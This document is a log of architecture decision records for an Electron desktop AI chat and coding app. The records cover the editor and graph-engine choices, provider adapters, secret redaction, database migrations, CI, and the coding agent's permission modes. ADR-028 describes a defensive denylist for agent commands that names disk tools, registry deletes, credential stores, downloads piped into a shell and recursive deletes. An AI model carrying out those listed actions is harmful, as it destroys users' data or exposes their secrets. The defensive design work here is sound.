# Decisions

Short ADR-style records of significant choices made during the production overhaul. Each has a status:
**Accepted**, **Proposed** (needs your approval or a spike), or **Superseded** (with a pointer).

## ADR-001 — Desktop only; the browser path is for development and tests

- **Status:** Accepted (owner approved execution plan, 2026-10-03)
- **Context:** The spec asks whether the product should be desktop (Tauri/Electron), web, or both, and wants
  Docker Compose if web. Flow is already a hardened Electron app with a loopback-only backend and a
  per-launch token. The coding tools execute commands on the user's machine.
- **Decision:** Ship desktop (Electron) only. Keep the backend's ability to serve the built renderer on
  loopback, because the Playwright suite and development use it. No Docker Compose deployment.
- **Consequences:** No multi-user auth, TLS or hosted secret storage to build. A web deployment later would
  need its own threat model for code execution.

## ADR-002 — Keep CodeMirror 6; no Monaco

- **Status:** Accepted (chosen 2026-10-02)
- **Context:** The spec names Monaco for the editor. The app already ships CodeMirror 6 (lazy-loaded, tested,
  inside the 700 KiB lazy-chunk budget). Monaco adds a ~3 MB chunk, its own workers and CSP changes.
- **Decision:** Keep CodeMirror 6. Use `@codemirror/merge` for unified and side-by-side diffs with per-chunk
  accept/reject; add language packs for Rust, Go, Java, C/C++, YAML, SQL and others.
- **Consequences:** No TypeScript IntelliSense in the editor. The bundle budget and CSP stay as they are.

## ADR-003 — Code graph engine: graphify's per-file parsers + our own incremental index

- **Status:** Superseded by ADR-029 (the Phase 6.0 spike missed the update target; option b taken)
- **Context:** Phase 0 measurements (AUDIT.md section 7): graphify 0.9.31 parses every required language and
  fully indexes ~180–190k LOC in about 55 s, but `graphify update` takes 50–70 s after a one-line change and
  98 s with nothing changed; its library `extract()` spends ~2 minutes in whole-repo cross-file resolution even
  when every file is cached. The spec wants under 1 s per changed file. Its nodes lack kind, line ranges,
  signatures, docstrings and LOC. The packaged app does not ship it.
- **Decision:** Pin and bundle `graphifyy==0.9.31`. Use its library extraction for the initial build, in a
  background worker, with cache and output under `<DATA_DIR>/graphs/<workspace>/`. For changes, re-parse only
  the changed files with graphify's per-file extractors, update our SQLite-backed index, and re-resolve the
  affected cross-file edges by name; reconcile with a debounced background full resolution. Enrich nodes with
  a tree-sitter outline pass (kind, end line, signature, docstring, LOC, language), git churn, directories,
  packages and test edges.
- **Consequences:** We depend on graphify's per-file extractor functions (pinned; adapter tested against
  recorded outputs). If the spike misses the target, the incremental path moves to our own tree-sitter queries
  (option b) and this ADR is superseded.

## ADR-004 — Graph renderer: Sigma.js + graphology (WebGL)

- **Status:** Accepted (owner approved execution plan, 2026-10-03)
- **Context:** The current map is a hand-written Canvas 2D renderer with an O(n²) force layout; it redraws and
  re-renders React on every pointer move. The spec wants smooth interaction with thousands of nodes, worker
  layouts, semantic zoom and graph algorithms.
- **Decision:** Replace it with Sigma 3 on graphology, ForceAtlas2 in a web worker, dagre for hierarchical
  layout in a worker, and graphology's community, metrics and shortest-path packages. Keep it in its own lazy
  chunk.
- **Consequences:** A rewrite of `components/graph/GraphView.tsx` and its layout worker, justified because the
  current design cannot reach the size target. The REST graph projections are reworked alongside.

## ADR-005 — Scope of the "should have" items

- **Status:** Accepted (chosen 2026-10-02)
- **Decision:** Build chat web search + fetch, the canvas panel and projects after the chat must-haves. Defer
  MCP client support for Code mode until after Phase 9.

## ADR-006 — How behaviour is verified live

- **Status:** Accepted (chosen 2026-10-02)
- **Decision:** Live checks use local Ollama and OpenRouter (your key, entered in Settings and stored in
  Windows Credential Manager). The native Anthropic adapter and the Tavily/Exa/Brave adapters are verified with
  recorded fixtures and reported as not run live. The "search provider configured" research scenario runs
  against a local SearXNG container (real results, no key). OpenRouter spend is kept small and reported.

## ADR-007 — Anthropic model defaults

- **Status:** Proposed
- **Context:** Checked against platform.claude.com on 2026-10-02: `claude-opus-5-5` (adaptive thinking always on,
  default effort `medium`), `claude-sonnet-5-5` (adaptive), `claude-haiku-4-5-20251001` (extended thinking with
  `budget_tokens`, no effort; retirement may start 2026-10-15). Effort is `output_config.effort`
  (`low`…`max`). The Models API returns limits and capabilities.
- **Decision:** Orchestration defaults to Opus 5.5, chat and research workers to Sonnet 5.5; titles and
  summaries use the cheapest model the live Models API still lists (Haiku 4.5 today, else Sonnet 5.5 at `low`
  effort). Every role is configurable per mode; capability flags come from the Models API, not a hard-coded
  table.
- **Update (2026-10-13):** The current lineup adds `claude-haiku-5-5` (adaptive thinking, default effort
  `medium`, retirement not before 2027-10-07); Haiku 4.5 is now a legacy model. The dated price table in
  `backend/app/usage.py` was refreshed from the pricing page. Sonnet 5.5 cache reads cost $0.10 per million
  tokens. Haiku 5.5 bills a whole call at higher rates once its prompt passes 100,000 tokens, which
  `PriceRates.long_prompt` models (B-060).

## ADR-008 — Version control during the overhaul

- **Status:** Accepted
- **Decision:** Work on `overhaul/production`. The pre-existing uncommitted work was committed first as three
  baseline commits (backend, frontend, desktop + docs). The CI workflows deleted in the working tree were
  restored, because the spec requires CI and the deletion was unexplained. `PROMPT.md` stays untracked; its
  content lives in `docs/OVERHAUL_SPEC.md`. Local conventional commits only: no push, tag or force operation.

## ADR-009 — End-to-end harness

- **Status:** Accepted
- **Decision:** A top-level `e2e/` package with its own pinned `@playwright/test`, so the renderer's build and
  unit-test configuration are untouched. Playwright starts a scripted OpenAI-compatible model, a stand-in
  search service and the real backend (serving the built renderer) on loopback ports 8930–8932, with a fresh
  data directory and workspace copy per run. Defects found by the audit are reproduced as characterization
  tests (`specs/audit-repros.spec.ts`) that assert the current behaviour; each is rewritten to assert the
  correct behaviour before its fix.

## ADR-010 — Windows readiness and dependency migration

- **Status:** Accepted (owner decisions and execution request, 2026-10-03)
- **Decision:** Complete all locally achievable features and Windows installer checks. Track signing,
  license selection, Linux packaging and hosted CI as separate distribution prerequisites. Do not choose
  a project license; prepare third-party notices. Preserve the US$5 total OpenRouter testing budget.
- **Decision:** Upgrade Tailwind to the current stable 4.x release and its Vite plugin to remove the
  unpatched Tailwind 3 build dependency chain. Preserve themes, visual behavior and sanctioned breakpoints;
  verify with unit/build and screenshot checks. Pin new dependencies exactly after registry verification.
- **Source:** https://tailwindcss.com/docs/upgrade-guide

## ADR-011 — Backed-up transactional SQLite upgrades

- **Status:** Accepted by the approved implementation plan; implemented in task 1.10 (2026-10-03).
- **Decision:** Consolidate transcript schemas through v7 into one baseline migration and add v8's
  migration ledger. Future features append ordered migration steps. Keep message IDs and content.
  Before a pending upgrade of either database, publish a private SQLite backup-API copy under app-data
  backups, including committed WAL state, and retain five per database. Fresh/current databases need no
  backup. A failed backup aborts the upgrade; a failed migration rolls back schema and stamps together.
- **Decision:** Execute migration statements without executescript's implicit commit, with one explicit
  write transaction. Refuse newer schemas before journal-mode changes. A v7 binary must not open v8;
  pre-upgrade backups remain independently readable for recovery.

## ADR-012 — Shared quality toolchain and import boundaries

- **Status:** Accepted within task 1.3 (2026-10-03).
- **Decision:** Use one root ESLint 10 flat configuration for frontend, desktop and e2e,
  with exact development pins and root-resolving wrappers. The accessibility plugin's
  older peer range is handled by a scoped override and ESLint's official compatibility
  adapter. Executable probes verify that hook and accessibility rules still reject defects.
  Keep the requested Ruff rule families enabled without adding suppression exceptions.
- **Decision:** Local pre-commit hooks use the checkout's Python environment and JavaScript
  dependencies, including secret and line-ending checks. Mechanical formatting is its own
  commit. Tests and integration runs consume a completed renderer build.
- **Decision:** Put the shared UTC clock in a dependency-free module. Operation models must
  not import the settings package, whose persistence imports operation models. Cold-process
  import regressions guard this boundary independently of test collection order.
- **Source:** https://eslint.org/blog/2024/05/eslint-compatibility-utilities/

## ADR-013 — Provider recording provenance and offline coverage

- **Status:** Implemented in the locally achievable part of task 1.4 (2026-10-03).
- **Decision:** Keep record/replay in a dedicated module exported through mock_client.
  Versioned fixtures store request structure and neutral stream events, with live,
  synthetic adapter and scripted origins explicitly distinguished. Bounded atomic
  publication redacts credential/account fields and exact known secrets, including
  secrets split across stream chunks. Preserve ordinary chunk boundaries, unknown
  usage, tool arguments and signed continuation data. Reject request-shape mismatch,
  exhaustion and concurrent capture; interruption remains a development-fixture error.
- **Decision:** Capture the installed local Ollama model with public prompts and only
  read_file/web_search tools. Research uses the existing canned corpus and retains its
  limited-source label. No command tool, model download or live search is authorized
  by this capture harness. Synthetic OpenRouter transport fixtures exercise the real
  adapter; live OpenRouter captures remain pending a configured credential-store profile.
- **Decision:** Publish Python branch coverage and frontend V8 coverage as ignored local
  artifacts. Bound frontend workers to two; run coverage separately from local inference.
  Record initial coverage honestly without inventing a production-readiness threshold.

## ADR-014 — Shared local and CI verification

- **Status:** Implemented in task 1.5 (2026-10-04); hosted runners remain unverified.
- **Decision:** One sequential Python runner executes the source and isolated-release
  gates. Build the renderer before backend/Electron tests so assets and CSP hashes
  form one completed snapshot. Keep Python vulnerability auditing outside the frozen
  environment. Both source platforms run scripted Chat/Code browser acceptance;
  Electron lifecycle acceptance is a separate Windows-only Playwright project.
  Known-defect reproductions remain outside the green CI acceptance suite until fixed.
- **Decision:** Pin official GitHub actions to verified release commits and use minimal
  permissions with checkout credentials disabled. Source CI retains Python 3.12 on
  Linux and pins the locally verified Python 3.14.6 on Windows, with Node 24.18.1.
  Reject Node 22.12 because ESLint 10 requires a newer supported runtime. Explicitly
  select the setup-python interpreter when creating a Windows environment.
- **Decision:** Release PowerShell steps stop on native command failures. A local probe
  confirmed that the old shell allowed a successful later command to mask failure;
  the corrected wrapper stops immediately. Keep signing checks and tag attestations
  behind their existing tag conditions. No push, tag, signature or attestation was made.
- **Verification boundary:** Local actionlint 1.7.12, Windows gates and script syntax
  are evidence for the definitions. Native Linux installation/packaging and hosted
  action execution, uploads and OIDC attestations require their actual runners.
- **Sources:** [actionlint](https://github.com/rhysd/actionlint/releases/tag/v1.7.12),
  [checkout](https://github.com/actions/checkout/releases/tag/v7.0.1),
  [setup-node](https://github.com/actions/setup-node/releases/tag/v7.0.0),
  [setup-python](https://github.com/actions/setup-python/releases/tag/v7.0.0),
  [upload-artifact](https://github.com/actions/upload-artifact/releases/tag/v7.0.1),
  [download-artifact](https://github.com/actions/download-artifact/releases/tag/v8.0.1),
  [attest-build-provenance](https://github.com/actions/attest-build-provenance/releases/tag/v4.2.2).

## ADR-015 — Typed environment configuration and honest provider availability

- **Status:** Implemented and locally verified, task 1.6 (2026-10-04).
- **Decision:** Use one frozen Pydantic model for the known backend environment
  variables, including auth, sandbox, frontend/cache paths and explicit live gates.
  Empty values retain existing defaults. Validate numeric bounds, booleans, URL/origin
  structure and directory targets before standalone startup opens services or emits
  READY. Errors identify the variable and correction without echoing input values;
  credential fields are omitted from repr. Keep existing storage paths and filenames.
- **Decision:** Preserve literal 1 as the sole environment opt-in for no-auth and live
  calls. Preserve existing sandbox execution access and permission policy. Explicitly
  selected headless clients require their model/key prerequisites; an absent provider
  reports unconfigured and raises an actionable error. Tests and demos inject clients.
- **Compatibility:** Programmatic partial Config objects remain useful for testing
  adapter configuration guards. The environment loader enforces headless startup
  prerequisites. Consumers that previously read changing environment values retain
  that behavior through the same typed loader, including auth and temporary test caches.
  Environment credentials remain plain strings for adapter compatibility, excluded from
  diagnostic representations; end-to-end transport/log redaction follows in task 1.7.
- **Scope:** Frontend VITE variables, packaging variables, OS/library integration and
  dynamic credential-store references keep their existing dedicated readers. The
  template regression accounts for every declared backend runtime variable.

## ADR-016 — Secret-safe diagnostics and error boundaries

- **Status:** Implemented and locally verified, task 1.7 (2026-10-04).
- **Decision:** Apply the audit redaction filter at LogRecord creation so every
  backend logger, including later Uvicorn handlers, receives sanitized printf
  arguments and traceback text. Preserve useful traceback frames while preventing
  a downstream formatter from regenerating the original exception text.
- **Decision:** Register configured and resolved credential values only in process
  memory. This also protects credentials without a recognizable provider prefix;
  retain retired values until restart so delayed failures remain protected. Keep
  credential references and OS storage names unchanged.
- **Decision:** Redact HTTP error details/headers and WS error events before they
  are sent or persisted. Unexpected turn/startup and persistence failures use
  friendly messages and log their tracebacks. Preserve redacted actionable
  configuration errors. Provider/search health, operation errors, document errors,
  graph status and vector health also redact stored or returned error text.
- **Decision:** Buffer complete native stderr lines with a UTF-8 decoder. Discard
  oversized lines while continuing to drain the pipe: truncating arbitrary chunks
  can expose a credential whose prefix crosses the boundary. Apply the same policy
  to managed vLLM logs. Native file/stdout logging redacts before truncation.
- **Verification boundary:** Planted credentials cover current logging, REST/WS,
  provider/vector/operation health and legacy audit exports. Task 1.9 must repeat
  these protections through the new diagnostics ZIP and native save action.

## ADR-017 — Consistent public failures and isolated renderer recovery

- **Status:** Implemented in task 1.8 (2026-10-04); final verification recorded in history/overhaul/PROGRESS.md.
- **Decision:** Keep legacy REST detail fields alongside canonical code, message, hint
  and server-generated request ID. Publish the error-code enum through OpenAPI and
  generated TypeScript. Apply security headers to every HTTP response, including
  errors handled outside Starlette's user middleware. Unexpected failures return
  friendly JSON while their redacted tracebacks stay in backend logs.
- **Decision:** Carry provider error codes through completion results and agent events.
  Normalize WebSocket errors at the envelope boundary so errors before connection
  creation also have recovery hints. Reliable failed/cancelled run outcomes remain
  task 2.6; this change does not claim those defects are fixed.
- **Decision:** Give route, settings, conversation, artifact, runtime and sidebar
  surfaces independent error boundaries. Retry remounts a failed panel; chunk imports
  retry once and offer reload after a persistent failure. Retain React 18 compatibility.
  Global failures notify the user and report only bounded error-class/surface metadata,
  excluding messages, stacks, URLs and application state. Reports are deduplicated
  in the renderer and capped at 30 per minute in the authenticated backend.
- **Decision:** Replace silent exception bodies and broad silent suppression with
  observed failures. Concrete filesystem, subprocess and SQLite contracts use narrow
  exception tuples. Provider/plugin cleanup and advisory callbacks may raise arbitrary
  Exceptions; their best-effort boundary logs them without replacing a primary failure.
  Cancellation and other BaseExceptions always propagate. An AST regression prevents
  reintroducing bare pass exception handlers.

## ADR-018 — Bounded support diagnostics with a fixed native save action

- **Status:** Implemented in task 1.9 (2026-10-04); verification recorded in history/overhaul/PROGRESS.md.
- **Decision:** Route backend and Uvicorn logs through a JSON formatter and rotating
  app-data file, retaining five 10 MiB backups. Contextvars correlate concurrent HTTP
  requests and agent runs without leaking identifiers into other tasks. Redact again
  when serializing structured extras, which arrive after LogRecord creation.
- **Decision:** Filter only ConnectionResetError/WinError 10054 from the named Windows
  Proactor connection-lost callback. All other event-loop exceptions reach the previous
  handler or asyncio's default handler. Restore handlers when an embedded lifespan exits.
- **Decision:** Export versions, public settings, stored health and recent run metadata
  with bounded, re-redacted log tails. Do not contact providers, export databases,
  transcripts, run snapshots or tool output. Preserve the native storage split: Electron
  passes only desktop.log beside DATA_DIR through validated environment configuration.
  Fixed log names, resolved containment and symlink rejection bound eligible files.
- **Decision:** The preload save action accepts no renderer arguments. Main validates
  the trusted frame and downloads only the authenticated backend diagnostics endpoint,
  with redirects denied, a deadline and a streamed byte limit. A native save dialog
  selects the destination; write a private temporary file then replace the selected file.
  Cancellation performs no download or filesystem write.

## ADR-019 — Provider-neutral parts and backward-compatible conversation storage

- **Status:** Implemented and locally verified for task 2.1 (2026-10-04).
- **Decision:** Extend the existing streaming seam with typed text, image and PDF
  parts, reasoning effort or budget, tool choice, stop sequences and cache hints.
  Binary parts require exactly one base64-data or unresolved-path source. Adapters
  never open paths; public attachment IDs, page/type/model limits and confined
  resolution belong to task 4.4. Invalid binary inputs are hidden in validation prose.
- **Decision:** Translate resolved images/PDFs to Chat Completions content parts;
  Ollama uses its images array and rejects direct PDF inputs. Reject unsupported
  explicit reasoning/tool controls rather than silently dropping them; model-specific
  discovery and UI gating remain 2.4. Preserve transient signed reasoning metadata
  independently of display text throughout the existing tool loop.
- **Decision:** Add schema v9's separate content_parts column through the ordered,
  backed-up migration path. Preserve message IDs and literal old text, including text
  that happens to look like JSON. Keep a text projection for existing REST/WS display
  consumers; do not put attachment bytes or paths into summaries, titles or replay UI.
- **Decision:** Cache counts are optional; missing counts differ from reported zero.
  Missing/incomplete/malformed primary usage remains unknown at the adapter seam.
  Require exact nonnegative JSON integers. Cumulative ledgers and explicit labeling of
  the loop's existing estimates remain 2.9. Binary context estimates use a conservative
  backstop until capability-aware counting in 2.8/4.4.
- **Decision:** Extend ProviderError with a typed kind, bounded redacted provider
  message and finite capped retry delay, retaining existing codes and delay aliases.
  Optional recording fields preserve this metadata while old version-1 fixtures stay
  readable. Status classification and shared retry behavior follow in 2.5.
- **Sources:** [OpenAI file inputs](https://developers.openai.com/api/docs/guides/file-inputs),
  [Ollama chat](https://docs.ollama.com/api/chat),
  [OpenRouter reasoning](https://openrouter.ai/docs/guides/best-practices/reasoning-tokens),
  [OpenRouter cache usage](https://openrouter.ai/docs/guides/best-practices/prompt-caching).

## ADR-020 — One bounded pre-output retry policy

- **Status:** Implemented and locally verified for task 2.5 (2026-10-04).
- **Decision:** Every streaming adapter uses the same exact transient HTTP statuses,
  typed permanent-error exclusions, full exponential jitter and capped server retry
  headers. Preserve 10-second connect and 90-second idle read defaults. Retry only
  before visible text or thinking; close each HTTP attempt before its backoff.
- **Decision:** HTTP dates and millisecond headers share a 60-second ceiling;
  server hints set a floor on the jitter delay. Cooperative cancellation propagates
  through both HTTP and sleep. Explicitly closing an outer partial stream closes the
  nested generator immediately. Retry notification presentation remains task 3.7.
- **Source:** [HTTPX timeout controls](https://www.python-httpx.org/advanced/timeouts/).

## ADR-021 — Native Anthropic messages and signed continuation blocks

- **Status:** Implemented and locally verified for task 2.2 (2026-10-04).
- **Decision:** Use direct HTTPX with the existing byte limits and shared retry policy.
  Extract bounded SSE framing for reuse by Anthropic and OpenAI-compatible adapters.
  Keep wire translation, stream state and transport in separate modules.
- **Decision:** Preserve the full ordered native response block sequence in transient
  provider_reasoning_details, including thinking signatures and redacted blocks. Copy
  this sequence into the next tool-round request unchanged; AgentLoop clears it when
  the user turn ends. Display reasoning stays separate from assistant text. No new
  database columns or archival-profile reactivation is required.
- **Decision:** Model discovery follows bounded cursor pagination. Cache input classes
  are summed once, cumulative output usage replaces earlier values, and missing counts
  remain unknown. Three optional cache breakpoints use system/last tool/last user blocks.
  Token counting reuses the exact input translation. Capability persistence and UI
  control gating remain task 2.4. Tests use documentation-derived offline fixtures;
  live Anthropic verification is explicitly unperformed without a configured key.
- **Update (2026-10-17, B-072):** every Claude model since Opus 4.7 rejects sampling
  parameters, and the adapter sent the profile temperature on every request without
  explicit thinking. What the Models API reports now decides the request shape, with no
  model-name rules: sampling parameters go only to a model reported as taking a manual
  thinking budget (`thinking.types.enabled`), which per the documentation is exactly the
  generation that still accepts them (Haiku 4.5, Opus and Sonnet 4.6); a model reported
  as taking adaptive but not manual thinking gets `{"type": "adaptive", "display":
  "summarized"}` when no effort is chosen; with nothing reported, neither is sent. A
  `refusal` stop reason becomes the `provider_refused` error.
- **Sources:** [Messages streaming](https://platform.claude.com/docs/en/build-with-claude/streaming),
  [Thinking](https://platform.claude.com/docs/en/build-with-claude/thinking),
  [Models API](https://platform.claude.com/docs/en/api/models),
  [Prompt caching](https://platform.claude.com/docs/en/build-with-claude/prompt-caching).

## ADR-022 — Activate generic compatible endpoints without reviving archives

- **Status:** Implemented and locally verified (2026-10-04); live OpenRouter prerequisite unpassed.
- **Decision:** Reuse OpenAICompatibleClient for the active openai_compatible kind,
  allowing an omitted credential. Use max_completion_tokens on api.openai.com and
  max_tokens elsewhere; provider-specific model capabilities remain task 2.4.
- **Decision:** Allow custom HTTPS endpoints and HTTP only on localhost, loopback,
  RFC1918 or IPv6 unique-local addresses. Reject metadata services, unsafe special
  addresses, ambiguous numeric hosts, embedded credentials, query strings and fragments.
  Normalize creation URLs before storing credentials. Provider endpoint permission
  does not alter the separate SSRF policy for web/Research tools.
- **Decision:** Preserve archived profiles and IDs. Activating their historical kind
  never clears archived flags; factories reject archived profiles even if a damaged
  row says enabled. New profiles, Settings and headless selection share the adapter.
- **Source:** [OpenAI output token limits](https://developers.openai.com/api/docs/guides/token-counting).

## ADR-023 — Keep model metadata scoped to endpoint and model

- **Status:** Implemented and locally verified for task 2.4 (2026-10-04).
- **Decision:** Backed-up settings migration v11 adds a bounded model catalog and
  profile reasoning preferences. Catalog keys include provider ID, canonical endpoint
  and model ID; switching identity clears incompatible defaults. Store selected model
  context/output limits and safe decimal pricing separately from untrusted raw responses.
- **Decision:** Use reported Anthropic effort/type flags, OpenRouter reasoning options
  and Ollama thinking.values. Omitted effort metadata hides the selector; mandatory
  reasoning excludes disable. Unknown capabilities remain unknown. Generic/vLLM
  settings allow explicit flags when discovery only supplies model IDs.
- **Decision:** Validate controls and known image/PDF/tool restrictions before network
  access and cap output at discovered limits. Connection probes bypass selected thinking
  defaults and omit unsupported tool schemas. Direct attachment UI remains task 4.4;
  library ingestion is separate from native image/PDF model input.
- **Decision:** Guard metadata writes with endpoint/model identity and an optimistic
  timestamp checked inside a write transaction; stale discoveries remain advisory.
- **Sources:** [Claude model metadata](https://platform.claude.com/docs/en/api/http/models/retrieve),
  [OpenRouter reasoning discovery](https://openrouter.ai/docs/guides/best-practices/reasoning-tokens),
  [Ollama thinking controls](https://docs.ollama.com/capabilities/thinking).

## ADR-024 — Retain interrupted output and isolate streaming render work

- **Status:** Implemented and fully locally verified for task 2.6 (2026-10-04).
- **Decision:** Own each pending provider read and close the nested async generators
  explicitly. Seal displayed text once on interruption, without unfinished tool calls
  or provider-private reasoning. Backed-up transcript v10 stores incomplete/error fields
  separately from model content; retain the partial answer in subsequent context.
- **Decision:** Preserve typed failure categories through retry and record terminal
  failed outcomes for loop errors. Connection-level degraded-service notices remain
  advisory. Only successfully completed Research can enter report delivery.
- **Decision:** Parse stable top-level Markdown blocks once and debounce highlighting
  of the live fence. Keep ambiguous lists/quotes/code together and use a complete parse
  when generation finishes; document-wide references use the complete parser throughout.
  Subscribe the conversation shell to item IDs, with separate live-row and scroll observers.
- **Decision:** Measure frame intervals against a clearly labeled synthetic provider
  reporting 20,000 completion tokens. This measures renderer behavior, not real-provider
  tokenization, latency or paid-provider quality.

## ADR-025 — Scoped tool runtime and bounded retained output

- **Status:** Implemented for 2.7 (2026-10-05); behavioral verification deferred by the owner.
- **Decision:** Store bounded tool maps in existing settings/session JSON. Resolve global → workspace →
  session, while capability denials, confinement, structural command policy and secondary command
  capabilities remain enforced. Session grants are runtime-owned, tool/kind scoped, and match exact
  raw command arguments; edited approvals are never remembered. Closing the runtime clears grants.
- **Decision:** Separate execution deadlines from approval deadlines. Pause the execution clock while
  awaiting a human decision; expire approval after ten minutes by default. Reap owned dispatch tasks
  when the agent itself is cancelled, including detached runs.
- **Decision:** Collect process output before live-preview truncation, redact combined text before disk,
  retain 2 MiB per call / 20 MiB per run / 256 MiB total, and prune by configurable privacy retention.
  Hash untrusted provider call IDs for file names. Serve output through authenticated typed REST only
  for a retained, existing run. History-disabled runs retain no output. This is bounded retained output;
  the UI explicitly labels truncation and expiry rather than promising unlimited process logs.
- **Verification:** Syntax/strict Windows and Linux typing, Ruff, targeted ESLint, TypeScript, generated
  contracts and secret scan pass. Decision, safety, retention, replay and UI tests remain pending.

## ADR-026 — Offline counting and bounded model-written context summaries

- **Status:** Implemented for 2.8 (2026-10-05); behavioral and packaged verification deferred.
- **Decision:** Ship the reviewed o200k BPE asset and its MIT license, verify the published SHA-256 before
  constructing tiktoken, and include assets in both source packages and PyInstaller. No runtime download
  or cache setup is needed. The tokenizer initializes lazily on a worker thread. Anthropic's native count
  has a five-second bound and falls back visibly; other models calibrate a UTF-8 estimate against usage.
- **Decision:** Budget instructions, tool schemas and output reserve. Missing or all-zero usage is
  estimated and labeled; provider-reported reasoning/cache fields remain separate. Compact complete
  older turns or older observations inside a long turn without splitting call/result pairs or removing
  signed provider continuation blocks. A bounded digest explicitly requires retrieval of exact details.
- **Decision:** A user-selected summary profile can reduce cost; otherwise use the conversation model.
  An unavailable selected profile uses a labeled deterministic extract. Limit summary output to 512
  tokens and at most three attempts per turn, cache repeated digests, persist the result independently
  of display text, and close independently allocated clients. Accounting integration is task 2.9.
- **Sources:** [Official encoding definition](https://github.com/openai/tiktoken/blob/main/tiktoken_ext/openai_public.py),
  [tiktoken 0.14.0 package](https://pypi.org/project/tiktoken/0.14.0/).

## ADR-027 — Chat mode storage: prompt branches, references, undoable delete

- **Status:** Implemented for Phase 4 (2026-10-06); behavioral verification consolidated in Phase 9.
- **Decision:** One transcript migration (schema 12, behind the automatic backup) adds `parent_id`,
  kept `reasoning` and `run_id` to messages; `active_leaf_id`, `pinned_at`, `deleted_at`, `project_id`
  and `settings_json` to sessions; `projects` and `attachments` tables; and FTS5 indexes over prompt and
  answer text and over titles, maintained by triggers. Existing conversations are back-filled as one
  chain in `seq` order and indexed from what is stored.
- **Decision:** Only prompts branch. Edit and regenerate both send a new prompt as a sibling of the one
  it replaces (`prompt.branch_from`), so one code path covers both and every branch point is a user
  message; `select_branch` moves the leaf to the newest continuation of a chosen sibling. The model and
  the transcript always see exactly the active path. Frames about the connection's view
  (`history_replaced`, `turn_persisted`, `session_title`) are never written to a run's replay log.
- **Decision:** Attachments are checked by content (signatures, UTF-8), stored once per SHA-256 under
  the data directory, and referenced from prompts as `attachment:<id>`; bytes are resolved per request
  by model capability (image part, native PDF within 100 pages / 20 MB, else isolated-worker text).
  The database never holds file bytes; exports list attachment names and sizes only.
- **Decision:** Delete from the UI is undoable (`DELETE …?undoable=true`): hidden at once, restorable
  for 15 minutes, purged on the next undoable delete or at startup. The plain DELETE keeps its
  immediate, complete erasure contract (vector memory included) for API callers.
- **Decision:** Presets and custom instructions live in the settings document (`chat` section), not a
  separate table: they are a handful of small user preferences that already need autosave, export and
  the settings migration fence. Per-conversation overrides (model, effort, instructions) are stored
  on the session and take effect when the conversation reconnects.
- **Decision:** KaTeX runs after rehype-sanitize from the sanitized math text with `trust: false`;
  Mermaid renders with `securityLevel: "strict"` into an `<img>` data URL. Mermaid's optional ELK layout
  (1.4 MiB) is stubbed at build time; the budget follows the overhaul PLAN.md, now in history/overhaul (entry < 500 KiB, lazy < 700 KiB).

## ADR-028 — Code mode: shadow-git turn snapshots, real PTYs, four permission modes

- **Status:** Implemented for Phase 5 (2026-10-07); behavioral verification consolidated in Phase 9.
- **Decision:** Turn checkpoints are a shadow git repository per workspace in app data
  (`<DATA_DIR>/checkpoints/<hash>.git`, work tree = the workspace), committed before every coding turn.
  It never touches the user's repository, index or branches and works in folders that are not
  repositories. Rollback (`POST /sessions/{id}/turns/{run}/rollback`) restores the snapshot's files,
  removes files created since, and first snapshots the replaced state so the rollback can be undone.
  `.gitignore` and a built-in list (dependency, build and cache folders) are excluded; locked files are
  skipped. Without git the per-file revert from 2.7 remains the fallback.
- **Decision:** Agent commands in trusted-host workspaces run on a pseudo-terminal (pywinpty/ConPTY on
  Windows, stdlib `pty` elsewhere) so output streams while they run; terminal control codes are stripped
  for the model. The workbench Shell is a separate authenticated socket (`/api/v2/terminal`) running the
  user's shell in a registered workspace with the credential-scrubbed environment, gated by the
  workspace's `terminal_access` capability. Docker workspaces keep their pipe-based runner.
- **Decision:** Permission modes Plan (`strict`, now deny-not-ask for writes, commands and repository
  changes), Ask (`supervised`), Auto-edit (new `auto_edit`: writes allowed, the rest asks) and Full auto
  (`full`). Stored values are unchanged for existing settings. Full auto honours an optional
  user-editable command-prefix allowlist (every part of a command chain must match); the built-in
  denylist (disk/boot tools, registry deletes, credential stores, downloads piped into a shell,
  recursive deletes outside the workspace) always wins.
- **Decision:** After a turn that edited files, detected project checks (or the workspace's own list)
  run under the `code_execution` decision; failures go back to the model as a follow-up turn in the same
  run, for a bounded number of rounds (default 2). Plan mode and no-exec workspaces report "not run".
- **Decision:** Root guidance is AGENTS.md/CLAUDE.md only, capped at 16 KB; nested instruction files reach
  the model once each, when it reads a file in their folder. README is no longer injected.

## ADR-029 — Code graph: our own tree-sitter index (supersedes ADR-003)

- **Status:** Implemented for Phase 6 (2026-10-09); behavioral verification consolidated in Phase 9.
- **Context:** The Phase 6.0 spike kept graphify's numbers from Phase 0: a one-file `graphify update`
  takes 50–98 s, because cross-file resolution is whole-repository, and calling its per-file extractors
  directly still left our side to re-resolve everything. The target is under 1 s per changed file.
  Running graphify also meant bundling a third-party CLI with 25 grammars, scrubbing its LLM labelling,
  and writing `graphify-out/` into users' repositories (B-019).
- **Decision:** Index with our own code (`backend/app/codegraph/`). It has four parts:
  - **Parsing.** Pinned tree-sitter grammars parse Python, JavaScript, TypeScript/TSX, Rust, Go, Java and
    C/C++. Each file yields an outline: symbols with kind, line range, signature, docstring and
    exported flag, plus import, call, extends and implements references.
  - **Storage.** Outlines are cached by mtime, size and content hash in
    `<DATA_DIR>/graphs/<key>/index.db` (SQLite, versioned by `INDEX_VERSION`).
  - **The graph.** It is held in memory as a networkx DiGraph:
    - nodes: directory, file, symbol and external package;
    - edges: contains, imports, calls, extends/implements, and tests (from a test file to the code it
      imports);
    - names resolve same-file first, then through the file's imports, then by a unique global name.
  - **Updates.** A change re-parses only the changed files, then re-links them and the files that
    import them or name their symbols.
- **Decision:** One runtime per workspace builds on a worker thread and is kept current by a debounced
  `watchfiles` watcher (Settings: "Keep the graph current", which also covers the agent's own edits applied
  at once). Progress and updates reach the open session as `graph_progress`, `graph_status` and
  `graph_updated` events, sent only after `ready`.
- **Decision:** Services answer from a snapshot:
  - lookup: fuzzy search (rapidfuzz), details, find/resolve;
  - relationships: N-hop neighbourhood, path (shortest, either direction), impact (transitive
    dependents with file and test counts);
  - whole-graph analysis: PageRank (own power iteration, no SciPy), Louvain communities, import cycles
    (SCCs), insights (entry points, hubs, unreferenced symbols), module summary and a local overview;
  - views: bounded projections (clusters, files, symbols; at most 2,500 nodes);
  - export: JSON and GraphML.
- **Decision:** REST is `/workspaces/{id}/codegraph/*` with typed response models, and the agent tool is
  `graph_query`. The tool's actions are find_symbol, callers, callees, path, impact, module_summary and
  overview, and `code_graph` stays as an alias so saved permissions resolve. The graphify runtime, its
  endpoints, settings fields and error codes are removed; retired settings keys are dropped on load.
